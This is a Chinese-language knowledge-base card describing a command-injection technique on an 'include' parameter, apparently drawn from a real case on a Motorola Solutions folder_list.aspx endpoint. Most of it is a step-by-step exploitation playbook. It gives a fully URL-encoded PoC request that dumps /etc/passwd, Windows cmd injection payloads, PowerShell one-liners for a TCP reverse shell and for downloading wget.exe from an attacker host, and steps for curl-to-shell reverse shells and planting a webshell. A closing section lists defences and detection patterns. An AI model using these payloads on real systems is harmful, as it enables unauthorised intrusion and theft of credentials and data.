---
id: web-generic-command-injection-include-param-quote-newline-urlencoding
title: include/filename 参数命令注入：单引号+%0a 闭合命令上下文、整段 URL 编码过请求解析，另附 Windows cmd &| 分隔符与 PowerShell 单行载荷
type: scenario
domain: web
path: web/generic
technique: command-injection-context-closure-url-encoding-windows-separators
tags:
- command-injection
- context-closure
- url-encoding
- waf-bypass
- windows
- powershell
- include-parameter
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V909
  verified_at: '2026-11-17T15:25:11+08:00'
  notes: 已对照 9127 原文与 img01-19 核对：真实案例为 Motorola Solutions folder_list.aspx 的 include 参数（img15 原始请求 type=txt&folder=...&include=...；img17 未编码 payload 含裸空格被 Apache/2.4.29 返回 400 Bad Request；img19 全量 URL 编码 payload 后响应回显 uid=33(www-data)、Linux ... GNU/Linux 与 /etc/passwd 内容），与卡内 PoC 的 %27%0a...%0a%27 编码串逐字一致；Windows 分隔符与 PowerShell 单行载荷与原文第四部分一致。已注明 400 系请求解析层问题而非 WAF。dedup 复核：与 wget 参数注入、命令名字符级绕过卡入口/绕过层不同，非同一链。未验证点：原文未给出服务端 include 参数进入 shell 的具体命令模板，短路原理为合理推断；未实际复现。
url: /docs/web/generic/web-generic-command-injection-include-param-quote-newline-urlencoding/
draft: false
kb_aliases:
- include 参数命令注入
- 单引号换行闭合命令注入
- URL 编码绕过 WAF 命令注入
- folder_list include 注入
- Windows cmd 注入 payload
---

## 一句话结论

当 `include` 等参数被应用拼进单引号或参数上下文中的 shell 命令时，用 `'` 加换行 `%0a` 先闭合原命令上下文、再追加 `whoami && id && uname -a && cat /etc/passwd`，最后用 `%0a'` 收尾；把整段 payload 全量 URL 编码后发送——服务端解码还原出可执行命令，而按原始请求匹配的过滤/解析层看不到空格等敏感字符。原文真实案例中未编码时因空格导致 400 Bad Request，全量编码后成功回显命令输出。Windows 目标同理：用 `&`、`&&`、`|`、`||`、换行与引号闭合拼接 `dir`/`ipconfig` 等命令，PowerShell 可单行完成反弹与下载。

## 原理

- **上下文闭合是前提**：注入值往往位于 `--include='<value>'`、`"...<value>..."` 之类的命令模板中。payload 需要先补一个 `'`（或 `"`）结束原引号，再用 `%0a`/`;`/`&&` 结束当前语句，随后才是攻击者命令；末尾再补 `%0a'` 让剩余模板部分落入新的空语句，避免语法错误导致整条命令不执行。
- **URL 编码跨越解析层差异**：HTTP 请求中的空格等字符在请求行/表单中可能被服务器直接拒绝（原文未编码 payload 返回 400 `Your browser sent a request that this server could not understand`）。把 `'`、空格、`&`、`/` 等全部编码为 `%XX` 后，请求本身合法通过；应用在参数解析时做一次 URL 解码，才把可执行命令交给 shell。WAF/日志看到的是编码串，真实命令只出现在解码后的后端。
- **为什么能执行**：最终效果等价于在 shell 里执行 `... --include='` 换行 `whoami && id && uname -a && cat /etc/passwd` 换行 `' ...`，`&&` 保证逐条执行，命令输出随应用响应回显（原文响应中包含 uid/gid/uname 与 /etc/passwd 内容）。
- **Windows cmd 的等价面**：cmd.exe 用 `&`（顺序执行）、`&&`（成功后执行）、`|`（管道）、`||`（失败后执行）拼接命令；先用 `'`/`"` 闭合参数上下文，再追加 `dir C:\`、`ipconfig /all` 等。PowerShell 场景可直接执行单行 TCP 反弹或 `(New-Object System.Net.WebClient).DownloadFile(...)` 下载后续工具。

## 触发条件

- 存在将参数（include、filename、template、path 等）拼接进 shell 命令的 sink，且该参数处于引号/选项上下文内。
- 应用对请求参数做一次 URL 解码后传给后端；服务器/WAF 按原始请求做匹配或对未编码字符（空格等）直接拒绝。
- 目标 shell 为 sh/bash（Unix）或 cmd.exe（Windows）；命令输出可回显或可外带。
- 原命令模板的引号/换行处理存在缺陷（未使用 escapeshellarg 或参数数组）。

## 利用步骤

1. 找到进入 shell 的参数（原文为 `include`），先发最小闭合 payload 观察报错：`include='%0aid%0a'`，确认返回 200 且出现命令输出或行为变化。
2. 判断上下文：若原文模板为 `'<value>'`，用 `'` 闭合；若为 `"<value>"`，用 `"`；不确定时同时尝试两种。
3. 构造完整命令：`'` + `%0a` + `whoami && id && uname -a && cat /etc/passwd` + `%0a` + `'`。
4. 全量 URL 编码后发送（空格→`%20`、`'`→`%27`、`&`→`%26`、`/`→`%2f`、换行→`%0a`）；若未编码导致 400/被拦，优先怀疑传输层解析而非 WAF 规则。
5. 在响应中确认命令输出；随后按需反弹 shell（`nc -l` + `curl http://ip:port/shell|sh` 或 `/dev/tcp`）或写入 webshell。
6. Windows：`include=' & dir C:\`、`" | ipconfig /all`、`%0a dir c:\` 等验证；成功后用 PowerShell 单行 TCP 反弹或 WebClient 下载工具。

## PoC

原文真实案例（ASP.NET 风格 `folder_list.aspx` 的 `include` 参数，闭合单引号并整体 URL 编码）：

```http
POST /folder_list.aspx HTTP/1.1
Host: <target>
Content-Type: application/x-www-form-urlencoded

type=txt&include=%27%0a%77%68%6f%61%6d%69%20%26%26%20%69%64%20%26%26%20%75%6e%61%6d%65%20%2d%61%20%26%26%20%63%61%74%20%2f%65%74%63%2f%70%61%73%73%77%64%0a%27
```

解码后等价的注入内容：

```text
' 
whoami && id && uname -a && cat /etc/passwd
'
```

响应中出现 `www-data`/uid、`Linux ... GNU/Linux` 与 `/etc/passwd` 内容（原文截图验证）。

Windows 代表性 payload（原文 Windows 章节）：

```text
' | dir        " && dir        %0a dir c:\        ;phpinfo();//
powershell -c "$client=New-Object System.Net.Sockets.TCPClient('<ip>',443);..."
powershell -c "(new-object System.Net.WebClient).DownloadFile('http://<ip>/wget.exe','C:\w.exe')"
```

## 变体与关联

- 变体：闭合字符按上下文换成 `"`、`)`、`]`；分隔符换 `%0a`、`;`、`&`、`&&`、`|`、`||`；结尾用 `#`/`%23` 注释掉模板剩余部分（原文用 `%0a'` 空语句收尾）。
- 变体：编码层可叠加（双重 URL 编码、`%2527`），或在后端会做多次解码时使用。
- 关联：[[web-php-rce-command-name-blacklist-equivalent-rewrites]]、[[web-php-rce-command-injection-space-slash-filter-bypass]]——命令名/空格/斜杠黑名单的字符级绕过，本卡补充的是上下文闭合与请求编码层，二者常叠加使用（先闭合，再对被禁字符做等价改写）。
- 关联：[[web-generic-waf-ngx-lua-truncated-args-body-inspection-bypass]]——WAF 检查内容与实际执行内容不一致的另一种形态。
- 边界：参数化执行、escapeshellarg、严格白名单时失效；服务器若先解码再按解码结果拦截则 URL 编码无效。

## 检测与防御

- 防御：使用参数数组执行（不经 shell）或 escapeshellarg/escapeshellcmd；不要拼接用户输入到命令模板。
- 防御：请求解析与安全检查使用同一份解码后的数据；对 `%27`、`%0a`、`%26`、`%7c` 等编码序列做规范化后再检测。
- 检测：参数中出现 `%27`/`%0a`/`%26`/`%7c` 组合、引号+换行闭合模式、`whoami &&`、`cat /etc/passwd` 等；响应中包含命令输出特征（uid=、/etc/passwd 行、uname 输出）；Web 进程派生 sh/cmd 子进程。
- Windows：关注参数中的 `&`、`|`、`%0a` 与 `powershell -c`、`DownloadFile`、`TCPClient` 等关键字。
